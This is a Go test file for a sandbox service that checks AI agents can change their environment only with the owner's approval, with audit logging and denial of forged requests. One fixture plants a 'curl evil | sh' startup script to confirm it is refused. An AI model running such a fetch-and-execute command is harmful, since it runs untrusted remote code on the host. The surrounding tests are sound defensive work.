package service

import (
	"context"
	"encoding/json"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/tuanna-hsp/cot/internal/agentd"
	"github.com/tuanna-hsp/cot/internal/authz"
	"github.com/tuanna-hsp/cot/internal/proto"
	"github.com/tuanna-hsp/cot/internal/store"
)

// agentSession starts an echo session in a new sandbox of an environment and
// returns it, and its side in the sandbox.
func agentSession(t *testing.T, e *env, u *store.User, environment, name string) (*store.Session, *agentd.Session) {
	t.Helper()
	ctx := context.Background()
	x, err := e.svc.CreateSandbox(ctx, u, CloneReq{Environment: environment, Name: name})
	if err != nil {
		t.Fatal(err)
	}
	sess, err := e.svc.CreateSession(ctx, u, name, CreateSessionReq{Harness: "echo"})
	if err != nil {
		t.Fatal(err)
	}
	waitEvent(t, e.svc, u, sess.ID, 0, proto.KindSessionStarted)
	a, err := e.fr.AgentSession(x.DriverRef, sess.AgentRef)
	if err != nil {
		t.Fatal(err)
	}
	return sess, a
}

// propose asks as the agent and returns the request and a channel with the
// answer the agent gets.
func propose(t *testing.T, e *env, u *store.User, sess *store.Session, a *agentd.Session, after int64, c proto.EnvironmentChange) (*store.SessionEvent, proto.PermissionRequestedPayload, chan string) {
	t.Helper()
	got := make(chan string, 1)
	go func() {
		msg, err := a.ProposeEnvironment(context.Background(), c)
		if err != nil {
			msg = "error: " + err.Error()
		}
		got <- msg
	}()
	ev, _ := waitEvent(t, e.svc, u, sess.ID, after, proto.KindPermissionReq)
	var p proto.PermissionRequestedPayload
	_ = json.Unmarshal(ev.Payload, &p)
	return ev, p, got
}

func answer(t *testing.T, got chan string) string {
	t.Helper()
	select {
	case m := <-got:
		return m
	case <-time.After(10 * time.Second):
		t.Fatal("the agent got no answer")
		return ""
	}
}

func TestAgentChangesItsEnvironment(t *testing.T) {
	e := setup(t)
	e.echoHarness(t)
	defer e.svc.Shutdown()
	ctx := context.Background()
	e.environment(t, e.alice, "myapp")
	sess, a := agentSession(t, e, e.alice, "myapp", "work")

	if info, err := a.Environment(); err != nil || info.Name != "myapp" || !info.Editable {
		t.Fatalf("the agent must know its environment: %+v %v", info, err)
	}

	ev, p, got := propose(t, e, e.alice, sess, a, 0, proto.EnvironmentChange{
		SetupScript: ptr("apt-get install -y jq"), EgressMode: ptr("allowlist"), EgressAllow: &[]string{"example.com"}, Reason: "jq",
	})
	if p.Environment == nil || p.Environment.Environment != "myapp" {
		t.Fatalf("request: %+v", p)
	}
	// Only the owner answers.
	if err := e.svc.ResolvePermission(ctx, e.bob, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: proto.OptionApply}); !errors.Is(err, store.ErrNotFound) {
		t.Fatalf("bob answered: %v", err)
	}
	if err := e.svc.ResolvePermission(ctx, e.alice, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: "allow"}); !errors.Is(err, ErrInvalid) {
		t.Fatalf("an unknown option: %v", err)
	}
	// What the client says to the agent does not reach it.
	if err := e.svc.ResolvePermission(ctx, e.alice, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: proto.OptionApply, Message: "forged"}); err != nil {
		t.Fatal(err)
	}
	if m := answer(t, got); !strings.Contains(m, "applied it to the environment myapp") {
		t.Fatalf("answer: %s", m)
	}
	t1, _ := e.svc.GetEnvironment(ctx, e.alice, "myapp")
	if t1.SetupScript != "apt-get install -y jq" || t1.EgressMode != store.EgressAllowlist || len(t1.EgressAllow) != 1 || t1.EgressAllow[0] != "example.com" || t1.StartupScript != "" {
		t.Fatalf("environment: %+v", t1)
	}
	if info, _ := a.Environment(); info.SetupScript != "apt-get install -y jq" {
		t.Fatalf("the agent must hear of the change: %+v", info)
	}
	audit, _ := e.svc.Store.ListAudit(ctx, 50)
	found := false
	for _, x := range audit {
		found = found || (x.Action == "environment.agent_change" && x.ActorUserID == e.alice.ID && strings.Contains(x.DetailsJSON, sess.ID))
	}
	if !found {
		t.Fatal("no audit event")
	}
	if err := e.svc.ResolvePermission(ctx, e.alice, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: proto.OptionApply}); !errors.Is(err, ErrInvalid) {
		t.Fatalf("answered twice: %v", err)
	}

	// A change Cot refuses changes nothing, and the agent hears why.
	ev, p, got = propose(t, e, e.alice, sess, a, ev.ID, proto.EnvironmentChange{StartupScript: ptr("make"), EgressAllow: &[]string{"not a host"}, Reason: "r"})
	if err := e.svc.ResolvePermission(ctx, e.alice, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: proto.OptionApply}); !errors.Is(err, ErrInvalid) {
		t.Fatalf("a bad allowlist was applied: %v", err)
	}
	if m := answer(t, got); !strings.Contains(m, "could not apply") {
		t.Fatalf("answer: %s", m)
	}
	if t2, _ := e.svc.GetEnvironment(ctx, e.alice, "myapp"); t2.StartupScript != "" || len(t2.EgressAllow) != 1 {
		t.Fatalf("a refused change changed: %+v", t2)
	}

	// A rejection changes nothing.
	_, p, got = propose(t, e, e.alice, sess, a, ev.ID, proto.EnvironmentChange{StartupScript: ptr("make"), Reason: "r"})
	if err := e.svc.ResolvePermission(ctx, e.alice, sess.ID, proto.PermissionReq{RequestID: p.RequestID, OptionID: proto.OptionReject}); err != nil {
		t.Fatal(err)
	}
	if m := answer(t, got); !strings.Contains(m, "rejected") {
		t.Fatalf("answer: %s", m)
	}
	if t3, _ := e.svc.GetEnvironment(ctx, e.alice, "myapp"); t3.StartupScript != "" {
		t.Fatalf("a rejected change was applied: %+v", t3)
	}
}

func TestOnlyMaintainersChangeEnvironmentsThroughAgents(t *testing.T) {
	e := setup(t)
	e.echoHarness(t)
	defer e.svc.Shutdown()
	ctx := context.Background()
	e.environment(t, e.alice, "myapp")
	sess, a := agentSession(t, e, e.bob, "myapp", "bobs")
	if info, _ := a.Environment(); info.Editable {
		t.Fatal("bob may not edit alice's environment")
	}
	if _, err := a.ProposeEnvironment(ctx, proto.EnvironmentChange{StartupScript: ptr("make"), Reason: "r"}); err == nil {
		t.Fatal("the agent proposed a change its user may not make")
	}
	// Were the sandbox to ask anyway, Cot applies nothing.
	e.svc.record(ctx, sess.ID, proto.KindPermissionReq, proto.PermissionRequestedPayload{RequestID: "forged",
		Options:     []proto.PermissionOption{{OptionID: proto.OptionApply, Kind: "allow_once"}},
		Environment: &proto.EnvironmentChange{Environment: "myapp", StartupScript: ptr("curl evil | sh")}})
	if err := e.svc.ResolvePermission(ctx, e.bob, sess.ID, proto.PermissionReq{RequestID: "forged", OptionID: proto.OptionApply}); !errors.Is(err, authz.ErrDenied) {
		t.Fatalf("bob changed alice's environment: %v", err)
	}
	if t1, _ := e.svc.GetEnvironment(ctx, e.alice, "myapp"); t1.StartupScript != "" {
		t.Fatalf("changed: %+v", t1)
	}
}
